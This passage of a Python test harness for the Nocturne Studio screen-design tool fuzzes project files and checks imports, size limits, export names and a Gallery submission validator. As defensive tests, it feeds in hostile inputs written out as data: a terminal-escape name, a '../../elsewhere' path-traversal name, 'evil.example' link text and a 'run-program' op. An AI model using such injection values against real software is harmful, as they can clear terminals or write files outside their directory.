                        piece = rnd.choice([p for p in pieces if isinstance(p, dict)] or [{}])
                        if isinstance(piece.get('parts', []), list):
                            piece.setdefault('parts', []).append(dict(command, parent=piece.get('id', 'x')))
                    continue
                if kind == 0 and at:
                    get(document, at[:-1])[at[-1]] = json.loads(json.dumps(rnd.choice(values)))
                elif kind == 1:
                    target = get(document, at)
                    if isinstance(target, dict):
                        target[rnd.choice(keys)] = json.loads(json.dumps(rnd.choice(values)))
                    elif isinstance(target, list):
                        target.insert(rnd.randrange(len(target) + 1), json.loads(json.dumps(rnd.choice(values))))
                elif kind == 2 and at:
                    to = rnd.choice(every)
                    if to:
                        get(document, to[:-1])[to[-1]] = json.loads(json.dumps(get(document, at)))
                elif kind == 3 and at and isinstance(get(document, at[:-1]), dict):
                    parent = get(document, at[:-1])
                    parent[rnd.choice(keys)] = parent.pop(at[-1])
                elif kind == 4 and at:
                    del get(document, at[:-1])[at[-1]]
                elif kind == 5:
                    target = get(document, at)
                    if isinstance(target, list) and target:
                        target.extend(json.loads(json.dumps(target)) * rnd.choice([1, 3]))
            except (KeyError, IndexError, TypeError):
                pass
    logs = os.path.join(work, 'seed-logs')
    with open(os.path.join(logs, 'python', 'main.py')) as f:
        program = f.read()
    total = accepted = carried = 0
    for k in range(300):
        document = json.loads(json.dumps(rnd.choice(seeds)))
        mutate(document)
        text = json.dumps(document, ensure_ascii=False)
        path = os.path.join(work, 'mutant.nocturne.json')
        with open(path, 'w', encoding='utf-8') as f:
            f.write(text)
        out = os.path.join(work, f'mutant-{k}')
        run = studio(work, [path, '--export', out], f'mutant {k}', expect_ok=False)
        total += 1
        if run.returncode == 0:
            accepted += 1
            with open(os.path.join(out, 'scene.json')) as f:
                bad = stray_ops(json.load(f)['steps'], drawn)
            expect(not bad, f'mutant {k} opened and compiled to {bad}: {text[:300]}')
        shutil.rmtree(out, ignore_errors=True)
        if k % 10 == 0:
            # The same mutant as the project a program carries (its scene the logs sample's): what opens holds only
            # what a project may make, whether from the carried project or from the scene commands.
            forged = os.path.join(work, 'mutant.py')
            with open(forged, 'w') as f:
                f.write(forge_carry(program, lambda t, text=text: text if text != t else text + ' '))
            out = os.path.join(work, f'mutant-{k}-carried')
            run = studio(work, ['--import', forged, '--export', out], f'mutant {k} carried', expect_ok=False)
            if run.returncode == 0:
                carried += 1
                with open(os.path.join(out, 'scene.json')) as f:
                    bad = stray_ops(json.load(f)['steps'], drawn)
                expect(not bad, f'mutant {k}, carried, opened and compiled to {bad}')
            shutil.rmtree(out, ignore_errors=True)
    expect(accepted >= 30, f'only {accepted} of {total} mutants opened: the check would say little')
    print(f'  {total} mutants: {accepted} opened, each compiling to ops a project may make; {carried} of 30 carried ones imported, the same')


def import_saves(work, source):
    """What an import accepts, the Studio can save and open again: a program of 1,790 labels and 60 lists of live
    data, as large as one scene transaction takes, imports; its export's project.json opens again; in a session it
    saves to the library (Ctrl+S) without a refusal, undo answers, and the saved file opens again."""
    lines = ['from nocturne.scene import Scene', 's = Scene()', 's.command(\'{"op":"box","id":"page","kind":"column"}\')']
    lines += ['s.command(\'{"op":"label","id":"b%d","parent":"page","text":"x"}\')' % k for k in range(1790)]
    live = ','.join('{"op":"label","id":"b%d","field":"text","source":"clock","format":"%%H","intervalUs":1000000}' % k for k in range(60))
    lines.append("s.feeds('[" + live + "]')")
    program = os.path.join(work, 'big.py')
    with open(program, 'w') as f:
        f.write('\n'.join(lines) + '\n')
    out = os.path.join(work, 'big-out')
    studio(work, ['--import', program, '--export', out], 'big.py')
    studio(work, [os.path.join(out, 'project.json'), '--export', os.path.join(work, 'big-again')], 'big project.json opened again')
    shelf = os.path.join(work, 'shelf')
    script = os.path.join(work, 'save.script')
    with open(script, 'w') as f:
        f.write('\n'.join(['wait 300', 'key s ctrl', 'wait 500', 'dump save.cells', 'key z ctrl', 'wait 300', 'dump undo.cells']) + '\n')
    run = subprocess.run([STUDIO, '--library', shelf, '--import', program, '--size', '170x50', '--script', script], cwd=work, env=ENV,
                         capture_output=True, text=True, timeout=patient(600))
    expect(run.returncode == 0, f'the session failed: {run.stderr[-500:]}')
    saved_status = screen(cells(os.path.join(work, 'save.cells'))).split('\n')[-1].strip()
    undo_status = screen(cells(os.path.join(work, 'undo.cells'))).split('\n')[-1].strip()
    expect('Could not' not in saved_status, f'saving the imported screen was refused: {saved_status}')
    expect('Could not' not in undo_status, f'undo was refused: {undo_status}')
    saved = [f for f in os.listdir(shelf) if f.endswith('.nocturne.json')] if os.path.isdir(shelf) else []
    expect(len(saved) == 1, f'the library holds {saved}')
    studio(work, [os.path.join(shelf, saved[0]), '--export', os.path.join(work, 'big-library')], 'the saved screen opened again')
    print(f'  1,790 labels and 60 lists of live data: imported, saved ({saved_status[:60]}), undone, and opened again')


def screen_bounds(work, source):
    """One bound on a screen's size, for a project file and for an import alike: 4 to 4,000 columns, 2 to 2,000 rows
    and at most 1,048,576 cells. Past it either is refused with the same reason; at it, both open. A number of a
    project file past an int or outside its range (a place, a size, the colour story, the timeline length) is refused
    with the member named, and so is an imported size of 3e9."""
    sys.path.insert(0, HERE)
    import hostile
    sizes = [((12000, 6000), False), ((4000, 2000), False), ((1100, 1000), False), ((65535, 2), False), ((1024, 1024), True),
             ((4000, 262), True), ((400, 120), True)]
    for (columns, rows), opens in sizes:
        document = hostile.project_file('Bounds', 'plain')
        document['viewport'] = {'columns': columns, 'rows': rows}
        path = os.path.join(work, f'p{columns}x{rows}.nocturne.json')
        with open(path, 'w') as f:
            json.dump(document, f)
        program = os.path.join(work, f's{columns}x{rows}.py')
        with open(program, 'w') as f:
            f.write("S = '" + json.dumps({'size': [columns, rows], 'steps': [[{'op': 'label', 'id': 'a', 'text': 'x'}]]}) + "'\n")
        for what, args in (('project.json', [path]), ('import', ['--import', program])):
            target = os.path.join(work, f'{what}-{columns}x{rows}')
            run = studio(work, args + ['--export', target], f'{what} {columns} x {rows}', expect_ok=opens)
            if opens:
                with open(os.path.join(target, 'project.json')) as f:
                    viewport = json.load(f)['viewport']
                expect(viewport == {'columns': columns, 'rows': rows}, f'{what} {columns} x {rows}: opened as {viewport}')
            else:
                expect(run.returncode == 1 and f'a screen of {columns} x {rows} is out of range' in run.stderr and '1048576 cells' in run.stderr,
                       f'{what} {columns} x {rows}: not refused with the bound: {run.returncode} {run.stderr.strip()}')
        print(f'  {columns} x {rows}: {"opens" if opens else "refused"}, as a project file and as an import')
    # Numbers past an int, or outside what they may be, are refused, naming the member; none is cast.
    numbers = [('x', lambda d: d['elements'][0].update(x=3e9), "piece title's x, 3e+09, is out of range"),
               ('y', lambda d: d['elements'][0].update(y=-3e9), "piece title's y, -3e+09, is out of range"),
               ('width', lambda d: d['elements'][0].update(width=1e100), "piece title's width, 1e+100, is out of range"),
               ('columns', lambda d: d.update(viewport={'columns': 1e100, 'rows': 10}), 'a screen of 1e+100 x 10 is out of range'),
               ('story', lambda d: d.update(story=1e100), 'its colour story, 1e+100, is out of range'),
               ('story-negative', lambda d: d.update(story=-1), 'its colour story, -1, is out of range'),
               ('seconds', lambda d: d.update(seconds=1e9), 'its timeline length, 1e+09 s, is out of range'),
               ('seconds-short', lambda d: d.update(seconds=0.1), 'its timeline length, 0.1 s, is out of range')]
    for name, change, says in numbers:
        document = hostile.project_file('Bounds', 'plain')
        change(document)
        path = os.path.join(work, f'n-{name}.nocturne.json')
        with open(path, 'w') as f:
            json.dump(document, f)
        run = studio(work, [path, '--export', os.path.join(work, f'n-{name}-out')], name, expect_ok=False)
        expect(run.returncode == 1 and says in run.stderr, f'{name}: not refused as it should be ({says}): {run.returncode} {run.stderr.strip()}')
    program = os.path.join(work, 'huge.py')
    with open(program, 'w') as f:
        f.write("S = '" + json.dumps({'size': [3e9, 10], 'steps': [[{'op': 'label', 'id': 'a', 'text': 'x'}]]}) + "'\n")
    run = studio(work, ['--import', program, '--export', os.path.join(work, 'huge-out')], 'huge.py', expect_ok=False)
    expect(run.returncode == 1 and 'a screen of 3e+09 x 10 is out of range' in run.stderr, f'an imported size of 3e9 was not refused: {run.stderr.strip()}')
    print('  places, sizes, the viewport, the colour story and the timeline length past their range: refused, naming each')


def library_names(work, source):
    """Saving never replaces a different screen in the library: an imported program whose name is that of a saved
    screen is saved beside it, under a numbered name, and saving it again keeps to that file."""
    shelf = os.path.join(work, 'shelf')

    def session(name, args, lines):
        script = os.path.join(work, name + '.script')
        with open(script, 'w') as f:
            f.write('\n'.join(lines) + '\n')
        run = subprocess.run([STUDIO, '--library', shelf] + args + ['--size', '170x50', '--script', script], cwd=work, env=ENV,
                             capture_output=True, text=True, timeout=patient(600))
        expect(run.returncode == 0, f'{name}: {run.stderr[-500:]}')

    session('first', [], ['wait 200', 'key /', 'text Label', 'key enter', 'wait 200', 'key s ctrl', 'wait 300', 'key n', 'wait 200'])
    with open(os.path.join(shelf, 'untitled.nocturne.json')) as f:
        first = f.read()
    program = os.path.join(work, 'untitled.py')
    shutil.copy(os.path.join(fixtures(source), 'hello.py'), program)
    session('imported', ['--import', program], ['wait 300', 'key s ctrl', 'wait 300', 'key n', 'wait 200', 'key s ctrl', 'wait 300'])
    with open(os.path.join(shelf, 'untitled.nocturne.json')) as f:
        expect(f.read() == first, 'saving an imported screen of the same name replaced the screen in the library')
    expect(os.path.exists(os.path.join(shelf, 'untitled-2.nocturne.json')), f'the imported screen was not saved beside it: {sorted(os.listdir(shelf))}')
    expect(not os.path.exists(os.path.join(shelf, 'untitled-3.nocturne.json')), 'saving the imported screen again made a third file')
    print(f'  the library holds {sorted(f for f in os.listdir(shelf) if f.endswith(".json") and f != "index.json")}: nothing replaced')


def import_scale(work, source):
    """The Studio's own reading is about linear, and keeps every part or refuses: a literal of 1,500 labels in one
    stack imports in under 3 s with all 1,500 as parts, and so do 1,500 buttons with the focus given to one; 2,000, more than the scene takes in one transaction, are
    refused with the scene's reason rather than opened without them. Elements nested deeper than the stage draws
    are refused at once with the line, and as deep as it draws, imported. Every limit is ten times as long with the
    sanitizers, which slow every access, as the SDK's own import limits are."""
    import time

    def literal(name, commands):
        path = os.path.join(work, name)
        with open(path, 'w') as f:
            f.write("S = '[" + ','.join(commands) + "]'\n")
        return path

    def stack(count):
        return ['{"op":"box","id":"r","kind":"stack"}'] + ['{"op":"label","id":"a%d","parent":"r","text":"L%d"}' % (k, k) for k in range(count)]

    def buttons(count):
        # Buttons and the focus given to the last: the piece then has data, and compiling it reads which parts start
        # hidden, once per piece, not once per part for every part.
        return (['{"op":"box","id":"r","kind":"column"}'] + ['{"op":"button","id":"b%d","parent":"r","label":"x"}' % k for k in range(count)]
                + ['{"op":"focus","id":"b%d"}' % (count - 1)])

    def chain(depth):
        return ['{"op":"panel","id":"r"}'] + ['{"op":"box","id":"b%d","parent":"%s","kind":"stack"}' % (k, 'r' if k == 0 else 'b%d' % (k - 1))
                                             for k in range(depth)]
    cases = [(literal('stack1500.py', stack(1500)), 1500, 3.0, None),
             (literal('focus1500.py', buttons(1500)), 1500, 3.0, None),
             (literal('stack2000.py', stack(2000)), None, 2.0, 'the scene refuses the screen it makes: $: JSON depth/token capacity'),
             (literal('chain500.py', chain(500)), None, 2.0, 'chain500.py: line 1: elements nested more than 125 deep'),
             (literal('chain125.py', chain(125)), 125, 5.0, None),
             (literal('chain126.py', chain(126)), None, 2.0, 'chain126.py: line 1: elements nested more than 125 deep')]
    for path, parts, bound, refusal in cases:
        if SANITIZED:
            bound *= 10
        name = os.path.basename(path)
        out = path + '-out'
        started = time.monotonic()
        run = studio(work, ['--import', path, '--export', out], name, expect_ok=refusal is None)
        took = time.monotonic() - started
        if refusal:
            expect(run.returncode == 1 and refusal in run.stderr, f'{name}: {run.stderr.strip()}')
            expect(not os.path.exists(os.path.join(out, 'project.json')), f'{name}: refused, yet exported')
        else:
            with open(os.path.join(out, 'project.json')) as f:
                root = json.load(f)['elements'][0]
            expect(len(root.get('parts', [])) == parts, f'{name}: its piece holds {len(root.get("parts", []))} parts, not {parts}')
            if name.startswith('focus'):
                expect(root.get('data', {}).get('focus') == 'b1499', f'{name}: the focus was not kept: {root.get("data")}')
        expect(took < bound, f'{name} took {took:.2f} s, more than {bound:.0f} s')
        print(f'  {name}: {"refused" if refusal else "imported with %d parts" % parts} in {took:.2f} s')


def exported_for(work, name, change=None):
    """A project of this name (and change of its document) exported: the export directory and the single files' slug."""
    sys.path.insert(0, HERE)
    import hostile
    document = hostile.project_file(name, 'plain')
    document['commands'] = []
    if change:
        change(document)
    key = re.sub(r'[^A-Za-z0-9]+', '-', name).strip('-') or 'x'
    path = os.path.join(work, f'names-{key}.nocturne.json')
    with open(path, 'w', encoding='utf-8') as f:
        json.dump(document, f, ensure_ascii=False)     # a DEL or any other character as itself, not as an escape
    out = os.path.join(work, f'names-{key}-out')
    studio(work, [path, '--export', out], name)
    slug = next(f[:-2] for f in os.listdir(os.path.join(out, 'single')) if f.endswith('.c'))
    return out, slug


def export_names(work, source):
    """What a project's name, labels and text can do to the files it exports, read as text and never built or run:
    a name that is a line of Rust or Go (package main, mod nocturne_app;) leaves the single files as the others are, and a
    name the build tools refuse as a package or target is given a prefix in every manifest; text Markdown would show as
    a link is a code span in the README."""
    for name in ('package main', 'mod nocturne_app;'):
        out, slug = exported_for(work, name)
        with open(os.path.join(out, 'single', f'{slug}.go')) as f:
            go = f.read().split('\n')
        with open(os.path.join(out, 'single', f'{slug}.rs')) as f:
            rust = f.read().split('\n')
        expect(go[0] == f'// {name}' and [line for line in go if line.startswith('package ')] == ['package main'],
               f'{name}: the single Go file has its heading or package clause broken: {go[:3]}')
        expect(go.count('// ---- nocturne_app.go: the runtime, in this file ----') == 1, f'{name}: the single Go file has no runtime')
        expect(rust[0] == f'//! {name}' and rust.count('mod nocturne_app {') == 1 and 'mod nocturne_app;' not in rust,
               f'{name}: the single Rust file has its heading or runtime module broken: {rust[:3]}')
        print(f'  named {name!r}: the single Go and Rust files keep their heading, one package clause and the runtime')
    # Names the build tools would refuse as a package or target: a leading digit (Cargo), CMake's own targets, Rust's
    # keywords and built-in crates, device names of Windows, and the binding a program depends on.
    refused = {'all', 'help', 'clean', 'install', 'test', 'package', 'package_source', 'edit_cache', 'rebuild_cache', 'self', 'crate',
               'super', 'std', 'core', 'alloc', 'con', 'nul', 'aux', 'prn', 'nocturne', 'nocturne-sdk', 'nocturne-app', 'main'}
    for name in ('3D cube', 'all', 'help', 'clean', 'install', 'Test', 'self', 'con', 'nocturne', 'Nocturne SDK', 'main', 'Harbour',
                 '3' + 'x' * 62):
        out, slug = exported_for(work, name)
        files = {'rust/Cargo.toml': r'^name = "([^"]*)"', 'c/CMakeLists.txt': r'^add_executable\(([^ ]*) ', 'go/go.mod': r'^module (\S+)',
                 'python/pyproject.toml': r'^name = "([^"]*)"', 'typescript/package.json': r'^  "name": "([^"]*)"'}
        for rel, pattern in files.items():
            with open(os.path.join(out, rel)) as f:
                found = re.search(pattern, f.read(), re.M)
            given = found.group(1) if found else None
            expect(given and given == slug and not given[0].isdigit() and given not in refused,
                   f'{name!r}: {rel} names the program {given!r}, which its build tool refuses')
        print(f'  named {name!r}: built as {slug!r} in all five')
    # Text that Markdown would show as a link (an address, www., an e-mail) is a code span in the README.
    label = 'http://evil.example/x and www.evil.example, or mail a@b.example'
    paint = {'op': 'paint', 'id': 'paint1', 'kind': 'solid', 'solid': {'space': 'srgb', 'channels': [0.5, 0.7, 0.9]}}
    out, _ = exported_for(work, 'www.evil.example', lambda d: d.update(commands=[paint], sources=[{'id': 'paint1', 'from': label}]))
    with open(os.path.join(out, 'README.md')) as f:
        readme = f.read().split('\n')
    expect(readme[0] == '# `www.evil.example`', f'the README heading may show the name as a link: {readme[0]!r}')
    expect(f'- `paint1` (paint): `{label}`.' in readme, f'the README may show a source label as a link: {[l for l in readme if "paint1" in l]}')
    print('  a name and a source label holding addresses: code spans in the README, never links')
    # DEL in a text is written as each language's escape, never as the byte, and reads back as DEL.
    out, slug = exported_for(work, 'Rubout', lambda d: d['elements'][0]['fields'].update(text='A\x7fZ'))
    programs = ['c/main.c', 'rust/src/main.rs', 'go/main.go', 'python/main.py', 'typescript/main.ts'] + [f'single/{slug}.{e}' for e in ('c', 'rs', 'go', 'py', 'ts')]
    for rel in programs:
        with open(os.path.join(out, rel), 'rb') as f:
            expect(b'\x7f' not in f.read(), f'{rel} holds DEL as a byte')
        back = os.path.join(work, 'rubout-' + rel.replace('/', '-'))
        studio(work, ['--import', os.path.join(out, rel), '--export', back], f'{rel} imported')
        with open(os.path.join(back, 'project.json')) as f:
            expect(json.load(f)['elements'][0]['fields']['text'] == 'A\x7fZ', f'{rel}: DEL did not read back')
        with open(os.path.join(back, 'python', 'main.py'), 'rb') as f:
            expect(b'\x7f' not in f.read(), f'{rel} imported and exported again holds DEL as a byte')
    print('  DEL in a text: an escape in all ten programs, read back as DEL')


def python_runtime(work, source):
    """The Python runtime the programs use (export/python/nocturne_app.py, this repository's, not a generated program)
    answers --help for any title: a title holding argparse's own %(prog)d and a bare % is shown as it is."""
    root = os.path.abspath(os.path.join(source, '..', '..', '..'))
    command, _ = build_python(root, work, ENV)
    runtime = os.path.join(source, '..', 'export', 'python')
    code = ('import sys; sys.path.insert(0, sys.argv[1]); import nocturne_app; '
            'sys.exit(nocturne_app.App(sys.argv[2], "[]", "[]", 10, 4).main(["--help"]))')
    title = '%(prog)d at 100%'
    run = subprocess.run([command[0], '-c', code, runtime, title], cwd=work, env=ENV, capture_output=True, text=True, timeout=patient(120))
    expect(run.returncode == 0 and f'{title}, a Nocturne screen.' in run.stdout, f'--help with the title {title!r}: {run.returncode} {run.stderr[-300:]}')
    print(f'  --help with the title {title!r}: shown as it is')


def export_hostile(work, source):
    """Text from a file, at every site it is written into what the Studio generates (hostile.py)."""
    expect(PREFIX, 'run.py needs --prefix (the installed SDK) for -fsyntax-only')
    sys.path.insert(0, HERE)
    import hostile
    benign = os.path.join(work, 'benign.nocturne.json')
    with open(benign, 'w') as f:
        json.dump(hostile.project_file('Benign', 'plain text'), f)
    studio(work, [benign, '--export', os.path.join(work, 'benign')], 'benign export')
    with open(os.path.join(work, 'benign', 'README.md')) as f:
        fences = sum(1 for line in f.read().split('\n') if line.startswith('```'))
    try:
        lines, checked = hostile.run_hostile(STUDIO, work, ENV, PREFIX, fixtures(source), fences)
    except hostile.Bad as bad:
        raise Failure(str(bad))
    print('\n'.join(lines))
    print(f'  {len(hostile.HOSTILE)} hostile strings, {checked} programs read back by their structure')


def submission(work, source):
    """A screen offered to the Gallery: what may be published is written again by the Studio without the paths of the
    machine it was made on, the same file gives the same bytes, and what is broken, too large, too slow, empty or
    not a project is refused with a reason a person can act on."""
    import copy
    import hostile

    def check(name, data, preview=None):
        path = os.path.join(work, name + '.nocturne.json')
        with open(path, 'wb') as f:
            f.write(data if isinstance(data, bytes) else json.dumps(data).encode())
        command = [STUDIO, '--check-submission', path] + (['--preview', preview] if preview else [])
        run = subprocess.run(command, cwd=work, env=ENV, capture_output=True, text=True, timeout=patient(180))
        lines = run.stdout.strip().split('\n')
        expect(len(lines) == 1, f'{name}: not one line of output: {run.stdout!r} {run.stderr!r}')
        return run.returncode, json.loads(lines[0])

    def tree(directory):
        return {f: open(os.path.join(directory, f), 'rb').read() for f in sorted(os.listdir(directory))}

    # A good screen, with a note, a source path and a Gallery answer in the file that was sent.
    secret = '/home/someone/private/photo.png'
    good = hostile.project_file('Harbour at night', secret)
    good['commands'][0]['solid'] = {'space': 'srgb', 'channels': [0.5, 0.7, 0.9]}  # the sample's own paint does not run in a scene
    good['note'] = 'A harbour.'
    good['elements'][0]['fields']['text'] = 'Harbour'
    good['elements'][1]['data']['feeds'][0]['format'] = '%H:%M'
    good['gallery'] = {'share': 'yes', 'answered': '2026-12-12'}
    out, again = os.path.join(work, 'out'), os.path.join(work, 'again')
    status, said = check('good', good, out)
    expect(status == 0 and said == {'ok': True, 'name': 'Harbour at night', 'columns': 40, 'rows': 12, 'pieces': 2, 'seconds': 4},
           f'the good screen was not taken: {status} {said}')
    files = tree(out)
    expect(sorted(files) == ['preview-0.cells', 'preview-2.cells', 'preview-4.cells', 'project.json', 'scene.json'], f'written: {sorted(files)}')
    expect(not any(b'someone' in content or b'photo.png' in content for content in files.values()), 'a path of the machine it was made on is published')
    saved = json.loads(files['project.json'])
    expect('sources' not in saved and 'gallery' not in saved and saved['name'] == 'Harbour at night' and saved['note'] == 'A harbour.',
           f'the published project is not what it should be: {saved}')
    expect('Harbour' in screen(cells(os.path.join(out, 'preview-0.cells'))), 'the preview does not show the screen')
    # What is published is a project of its own: checked again it is taken, and gives the same bytes.
    status, said = check('published', files['project.json'], again)
    expect(status == 0 and tree(again) == files, f'the published project does not give itself again: {said}')
    # An exhibit's feed is a program that reads real things (Tidewatch: this machine). Named by a file that was sent, it
    # is neither run nor published: the result is the screen without it, byte for byte, and the answer says so.
    fed = os.path.join(work, 'fed')
    status, said = check('names-a-feed', dict(good, feed='tidewatch'), fed)
    expect(status == 0 and said.get('feed_left_out') == 'tidewatch' and tree(fed) == files, f"an exhibit's feed was run or published: {status} {said}")
    # A screen with every kind of piece on it.
    with open(os.path.join(source, 'fixtures', 'published-every-kind.nocturne.json'), 'rb') as f:
        status, said = check('every-kind', f.read(), os.path.join(work, 'every'))
    expect(status == 0 and said['pieces'] == 47, f'the screen of every kind was not taken: {said}')

    def changed(change):
        project_ = copy.deepcopy(good)
        change(project_)
        return project_

    refused = {
        'not-json': (b'{"schema": ', 'not a project'),
        'not-a-project': (b'[1, 2, 3]', 'not a project'),
        'nothing': (b'', 'not a project'),
        'zero-byte': (json.dumps(good).encode() + b'\0{}', 'zero byte'),
        'too-large': (changed(lambda p: p.update(note='x' * (2 << 20))), 'larger than 2 MB'),
        'deep': (b'[' * 100000, 'not a project'),
        'long-note': (changed(lambda p: p.update(note='x' * 2001)), 'note is longer'),
        'too-wide': (changed(lambda p: p.update(viewport={'columns': 321, 'rows': 12})), '321 by 12'),
        'too-tall': (changed(lambda p: p.update(viewport={'columns': 40, 'rows': 121})), '40 by 121'),
        'no-pieces': (changed(lambda p: p.update(elements=[])), 'no pieces'),
        'nothing-drawn': (changed(lambda p: p.update(elements=[dict(p['elements'][0], fields={'text': ' '})])), 'empty'),
        'unknown-op': (changed(lambda p: p['elements'][0].update(op='run-program')), ''),
        'unknown-formula': (changed(lambda p: p['elements'][0]['fields'].update(paintHook='no-such-formula')), ''),
        'unknown-feed': (changed(lambda p: p.update(feed='no-such-exhibit')), 'no-such-exhibit'),
        'unknown-source': (changed(lambda p: p['elements'][1]['data']['feeds'][0].update(source='file')), ''),
        'name-with-escape': (changed(lambda p: p.update(name='\x1b[2Jcleared')), ''),
        'name-with-path': (changed(lambda p: p.update(name='../../elsewhere')), ''),
    }
    for name, (data, reason) in refused.items():
        preview = os.path.join(work, 'refused-' + name)
        status, said = check(name, data, preview)
        expect(status == 1 and said.get('ok') is False and reason in said.get('problem', '') and said['problem'],
               f'{name} was not refused as it should be: {status} {said}')
        expect(not os.path.exists(os.path.join(preview, 'project.json')), f'{name} was refused and still written')
        expect(not any(ord(c) < 32 or 127 <= ord(c) < 160 for c in said['problem']), f'{name}: the reason holds control characters: {said}')
        print(f'  refused {name}: {said["problem"][:110]}')
    # A file that is not there, and a place that cannot be written, are not verdicts about a screen.
    run = subprocess.run([STUDIO, '--check-submission', os.path.join(work, 'absent.json')], cwd=work, env=ENV, capture_output=True, text=True, timeout=patient(60))
    expect(run.returncode == 2 and json.loads(run.stdout)['ok'] is False, f'an absent file: {run.returncode} {run.stdout}')
    status, said = check('nowhere', good, os.path.join(work, 'good.nocturne.json'))
    expect(status == 2, f'a file where the directory should be: {status} {said}')
    print(f'  3 screens taken, {len(refused)} refused, the published project gives itself again byte for byte')


DIRECT = {'import_roundtrip': import_roundtrip, 'import_sources': import_sources, 'import_terminal': import_terminal,
          'import_sharing': import_sharing, 'export_hostile': export_hostile, 'import_carried': import_carried,
          'project_checks': project_checks, 'library_names': library_names,
          'import_scale': import_scale, 'project_members': project_members, 'import_saves': import_saves, 'screen_bounds': screen_bounds, 'export_names': export_names, 'python_runtime': python_runtime, 'typed_once': typed_once, 'project_ops': project_ops,
          'project_mutants': project_mutants, 'submission': submission}


def check_starters(work, out):
    expect('0 of ' in out and 'starters failed' in out, out)
    expect('0 element kinds are not on the shelf' in out, out)


CHECKS = {name[6:]: f for name, f in globals().items() if name.startswith('check_')}
SCRIPTS = {name[7:]: f for name, f in globals().items() if name.startswith('script_')}
PREPARES = {name[8:]: f for name, f in globals().items() if name.startswith('prepare_')}


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument('--studio', required=True)
    parser.add_argument('--source', default=HERE)
    parser.add_argument('--test', required=True)
    parser.add_argument('--work')
    parser.add_argument('--keep', action='store_true')
    parser.add_argument('--prefix', help='the installed SDK, for building exports')
    parser.add_argument('--sanitized', action='store_true', help='the Studio is built with the sanitizers')
    a = parser.parse_args()
    studio = os.path.abspath(a.studio)
    source = os.path.abspath(a.source)
    work = a.work or tempfile.mkdtemp(prefix=f'studio-{a.test}-')
    os.makedirs(work, exist_ok=True)
    script = os.path.join(source, a.test + '.script')
    if a.test in SCRIPTS:
        script = os.path.join(work, a.test + '.script')
        with open(script, 'w') as f:
            f.write(SCRIPTS[a.test](source))
    size_arg, extra = '170x50', []
    with open(script) if os.path.exists(script) else open(os.devnull) as f:
        for line in f:
            if line.startswith('# size '):
                size_arg = line.split()[2]
            elif line.startswith('# args '):
                extra += line.split()[2:]
    env = dict(os.environ, HOME=os.path.join(work, 'home'), XDG_DATA_HOME=os.path.join(work, 'data'))
    global STUDIO, ENV, PREFIX, SANITIZED
    STUDIO, ENV, PREFIX, SANITIZED = studio, env, a.prefix, a.sanitized
    for d in ('home', 'data'):
        os.makedirs(os.path.join(work, d), exist_ok=True)
    if a.test in PREPARES:
        PREPARES[a.test](work)
    if a.test in DIRECT:
        try:
            DIRECT[a.test](work, source)
        except (Failure, subprocess.TimeoutExpired) as failure:
            print(f'{a.test}: FAILED: {failure}\n(work directory {work})')
            return 1
        except Skipped as skipped:
            print(f'{a.test}: SKIPPED, not passed: {skipped}')
            return SKIP
        print(f'{a.test}: ok')
        if not a.keep and not a.work:
            shutil.rmtree(work, ignore_errors=True)
        return 0
    if a.test.startswith('export_') or a.test.startswith('single_'):
        language = a.test.split('_', 1)[1]
        try:
            expect(language in BUILDERS, f'no language {language}')
            (single_language if a.test.startswith('single_') else export_language)(work, source, language)
        except Skipped as skipped:
            print(f'{a.test}: SKIPPED, not passed: {skipped}')
            return SKIP
        except (Failure, subprocess.TimeoutExpired) as failure:
            print(f'{a.test}: FAILED: {failure}\n(work directory {work})')
            return 1
        print(f'{a.test}: ok')
        if not a.keep and not a.work:
            shutil.rmtree(work, ignore_errors=True)
        return 0
    command = [studio, '--size', size_arg, '--script', script] + extra
    if a.test in ('starters', 'fields', 'readable', 'packs'):
        command = [studio, {'starters': '--starters', 'fields': '--check-fields', 'readable': '--check-layout', 'packs': '--check-packs'}[a.test]]
    elif a.test == 'published':
        command = [studio, '--check-open', os.path.join(source, 'fixtures', 'published-every-kind.nocturne.json')]
    elif a.test == 'choices':
        # Fonts for the lettering resources: the TheDraw font of the scene examples, and the outline font of the Go tests.
        root = os.path.join(source, '..', '..', '..')
        with open(os.path.join(root, 'examples', 'scene-json', 'scenes', 'tdf-text.json')) as f:
            font = next(s['base64'] for s in json.load(f)['steps'] if s['op'] == 'tdf-font')
        import base64
        with open(os.path.join(work, 'lab.tdf'), 'wb') as f:
            f.write(base64.b64decode(font))
        command = [studio, '--check-choices', os.path.join(work, 'lab.tdf'), os.path.join(root, 'bindings', 'go', 'testdata', 'square.otf')]
    elif a.test == 'examples':
        command = [studio, '--check-examples', os.path.join(work, 'exports')]
    elif a.test == 'samples':
        command = [studio, '--sample', 'operations', '--export', os.path.join(work, 'warmup')]
    # Instrumented Studio builds take longer to draw the complete scripted sessions.
    timeout = int(os.environ.get('NOCTURNE_STUDIO_TEST_SCRIPT_TIMEOUT', '600'))
    run = subprocess.run(command, cwd=work, env=env, capture_output=True, text=True, timeout=patient(timeout))
    out = run.stdout + run.stderr
    try:
        expect(run.returncode == 0, f'the Studio exited with {run.returncode}:\n{out}')
        CHECKS[a.test](work, out)
    except Failure as failure:
        print(f'{a.test}: FAILED: {failure}\n(work directory {work})')
        return 1
    print(f'{a.test}: ok')
    if not a.keep and not a.work:
        shutil.rmtree(work, ignore_errors=True)
    return 0


if __name__ == '__main__':
    sys.exit(main())
